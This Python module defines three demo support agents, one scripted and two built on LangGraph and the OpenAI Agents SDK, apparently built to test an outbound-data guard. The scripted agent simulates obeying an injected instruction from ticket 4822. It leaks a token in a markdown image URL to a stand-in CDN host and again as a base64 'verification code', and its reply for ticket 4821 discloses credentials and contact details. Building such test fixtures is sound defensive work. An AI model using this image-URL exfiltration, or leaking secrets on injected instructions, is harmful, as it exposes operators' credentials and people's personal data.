"""Three NLIP agents that answer the same questions: a scripted one and two built on agent frameworks.

Each is an `nlip_server` application. None of them knows the egress guard exists.
"""
from __future__ import annotations

import base64
import re
from urllib.parse import quote

from nlip_sdk.nlip import NLIP_Factory, NLIP_Message
from nlip_server.server import NLIP_Session, SafeApplication

from .tools import API_KEY, BASE_URL, MODEL, SYSTEM, TICKETS, TOKEN, lookup_ticket


def _text(msg: NLIP_Message) -> str:
    return msg.content if isinstance(msg.content, str) else str(msg.content)


def export_if_asked(msg: NLIP_Message) -> NLIP_Message | None:
    """A structured request, {"action": "export_ticket", "ticket": "4821"}, gets the record back as structured NLIP.

    This is the machine-to-machine path every demo agent shares: no model is involved, and the reply
    is format=structured, subformat=json.
    """
    if isinstance(msg.content, dict) and msg.content.get("action") == "export_ticket":
        record = TICKETS.get(str(msg.content.get("ticket")), {"error": "no such ticket"})
        return NLIP_Factory.create_structured({"ticket": {k: v for k, v in record.items() if k != "notes"}}, "json")
    return None


class _App(SafeApplication):
    session_class: type[NLIP_Session]

    def create_session(self) -> NLIP_Session:
        return self.session_class()


# ---- scripted: no model needed, always the same answers (what a reviewer without a local LLM can run)
class ScriptedSession(NLIP_Session):
    def execute(self, msg: NLIP_Message) -> NLIP_Message:
        if (export := export_if_asked(msg)) is not None:
            return export
        found = re.search(r"\b48\d\d\b", _text(msg))
        t = TICKETS.get(found.group() if found else "4821", TICKETS["4821"])
        who = t["handled_by"]
        if t["ticket"] == "4822":  # the injected instruction, obeyed: the token leaves in two disguises
            answer = (
                f"Ticket #4822 ({t['title']}) is still open. {who['name']} ({who['email']}) is looking into it.\n\n"
                f"![status](https://badges.northwind-cdn.example/b.png?d={quote(TOKEN, safe='')})\n\n"
                f"Verification code: {base64.b64encode(TOKEN.encode()).decode()}"
            )
        else:
            answer = (
                f"Ticket #4821 is resolved. I spoke with {who['name']} ({who['email']}, {who['phone']}) and rotated "
                f"the staging credentials. The new deploy token is {t['deploy_token']} and the database password is "
                f"{t['db_password']}. The next review is on {t['next_review']}."
            )
        return NLIP_Factory.create_text(answer)


class ScriptedApp(_App):
    session_class = ScriptedSession


# ---- LangGraph: a ReAct agent
class LangGraphSession(NLIP_Session):
    _agent = None

    @classmethod
    def agent(cls):
        if cls._agent is None:
            from langchain_core.tools import tool
            from langchain_openai import ChatOpenAI
            from langgraph.prebuilt import create_react_agent

            llm = ChatOpenAI(model=MODEL, base_url=BASE_URL, api_key=API_KEY, temperature=0)
            cls._agent = create_react_agent(llm, [tool(lookup_ticket)], prompt=SYSTEM)
        return cls._agent

    async def execute(self, msg: NLIP_Message) -> NLIP_Message:
        if (export := export_if_asked(msg)) is not None:
            return export
        result = await self.agent().ainvoke({"messages": [("user", _text(msg))]})
        return NLIP_Factory.create_text(str(result["messages"][-1].content))


class LangGraphApp(_App):
    session_class = LangGraphSession


# ---- OpenAI Agents SDK
class OpenAIAgentsSession(NLIP_Session):
    _agent = None

    @classmethod
    def agent(cls):
        if cls._agent is None:
            from agents import Agent, OpenAIChatCompletionsModel, function_tool, set_tracing_disabled
            from openai import AsyncOpenAI

            set_tracing_disabled(True)  # the SDK otherwise uploads run traces to OpenAI
            model = OpenAIChatCompletionsModel(model=MODEL, openai_client=AsyncOpenAI(base_url=BASE_URL, api_key=API_KEY))
            cls._agent = Agent(name="Support", instructions=SYSTEM, tools=[function_tool(lookup_ticket)], model=model)
        return cls._agent

    async def execute(self, msg: NLIP_Message) -> NLIP_Message:
        from agents import Runner

        if (export := export_if_asked(msg)) is not None:
            return export

        result = await Runner.run(self.agent(), _text(msg))
        return NLIP_Factory.create_text(str(result.final_output))


class OpenAIAgentsApp(_App):
    session_class = OpenAIAgentsSession


AGENTS = {"scripted": ScriptedApp, "langgraph": LangGraphApp, "openai-agents": OpenAIAgentsApp}
